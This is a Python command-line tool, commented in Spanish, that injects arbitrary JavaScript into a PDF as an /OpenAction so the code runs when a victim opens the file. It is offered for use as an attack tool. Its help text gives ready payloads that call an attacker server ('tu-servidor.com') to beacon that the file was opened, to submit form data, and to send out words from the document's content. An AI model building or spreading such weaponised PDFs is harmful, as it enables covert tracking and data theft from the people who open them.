#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import argparse
import pikepdf
import sys
import os

# --- Mensajes de color para la consola ---
class colors:
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    RED = '\033[91m'
    BLUE = '\033[94m'
    ENDC = '\033[0m'

def print_info(message):
    """Imprime un mensaje informativo."""
    print(f"{colors.YELLOW}[*] {message}{colors.ENDC}")

def print_success(message):
    """Imprime un mensaje de éxito."""
    print(f"{colors.GREEN}[+] {message}{colors.ENDC}")

def print_error(message):
    """Imprime un mensaje de error y sale del script."""
    print(f"{colors.RED}[-] {message}{colors.ENDC}", file=sys.stderr)
    sys.exit(1)

def print_instruction(message):
    """Imprime una instrucción importante para el usuario."""
    print(f"{colors.BLUE}{message}{colors.ENDC}")

def inject_js_into_pdf(input_file, output_file, js_payload):
    """
    Inyecta un payload de JavaScript en un archivo PDF.

    El script añade una acción /OpenAction al catálogo del PDF, que ejecuta
    el código JavaScript cuando el archivo es abierto.

    Args:
        input_file (str): Ruta al archivo PDF de entrada.
        output_file (str): Ruta para guardar el archivo PDF modificado.
        js_payload (str): El código JavaScript a inyectar.
    """
    if not os.path.exists(input_file):
        print_error(f"El archivo de entrada '{input_file}' no fue encontrado.")

    try:
        print_info(f"Abriendo el archivo PDF de entrada: '{input_file}'")
        # Abrir el PDF con pikepdf
        pdf = pikepdf.Pdf.open(input_file)

        # Crear el objeto de acción JavaScript
        # Este diccionario le dice al lector de PDF que debe ejecutar JavaScript.
        # /S -> /JavaScript (Define el tipo de acción)
        # /JS -> (código) (Contiene el payload de JavaScript)
        js_action = pikepdf.Dictionary(
            S=pikepdf.Name.JavaScript,
            JS=pikepdf.String(js_payload)
        )

        print_info("Creando la acción de apertura (/OpenAction)...")
        # Acceder al catálogo raíz del PDF y añadir/sobrescribir la /OpenAction
        # Esto asegura que nuestro código se ejecute al abrir el documento.
        pdf.Root.OpenAction = js_action
        
        print_info(f"Guardando el archivo modificado en: '{output_file}'")
        # Guardar el PDF modificado. pikepdf se encarga de preservar el resto del contenido.
        pdf.save(output_file)
        
        print_success("¡Payload de JavaScript inyectado exitosamente!")
        print_instruction(f"\nEl archivo '{output_file}' ejecutará el JavaScript al ser abierto en un lector de PDF compatible.")

    except pikepdf.errors.PdfError as e:
        print_error(f"Ocurrió un error de pikepdf al procesar el archivo: {e}")
        print_error("El PDF de entrada podría estar corrupto o protegido con contraseña.")
    except Exception as e:
        print_error(f"Ocurrió un error inesperado: {e}")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(
        description="Herramienta para inyectar JavaScript en archivos PDF a través de /OpenAction.",
        epilog="""Ejemplos de uso para la opción -js:

  1. Inyectar una alerta simple (Prueba de Concepto):
     -js "app.alert('Hola desde JavaScript!');"

  2. Forzar una petición a un servidor (OOB simple):
     -js "app.launchURL('http://tu-servidor.com/pdf_abierto');"

  3. Exfiltrar datos de un formulario a tu servidor:
     -js "this.submitForm('http://tu-servidor.com/captura_de_datos');"

  4. Exfiltrar una palabra específica del contenido del PDF (ej. la 10ª palabra de la 1ª página):
     -js "var palabra = this.getPageNthWord(0, 9); app.launchURL('http://tu-servidor.com/?p=' + palabra);"

Comando completo:
  python3 %(prog)s -i entrada.pdf -o salida.pdf -js "app.launchURL('http://tu-servidor.com');"
""",
        formatter_class=argparse.RawTextHelpFormatter
    )
    parser.add_argument("-i", "--input", required=True, help="Archivo .pdf de entrada.")
    parser.add_argument("-o", "--output", required=True, help="Nombre del archivo .pdf de salida modificado.")
    parser.add_argument("-js", "--javascript", required=True, dest="js_payload", help="Payload de JavaScript a inyectar. Ver ejemplos abajo.")

    args = parser.parse_args()
    
    # Mensaje de advertencia sobre la librería
    print_instruction("Esta herramienta requiere la librería 'pikepdf'. Si no la tienes, instálala con: pip install pikepdf")

    inject_js_into_pdf(args.input, args.output, args.js_payload)
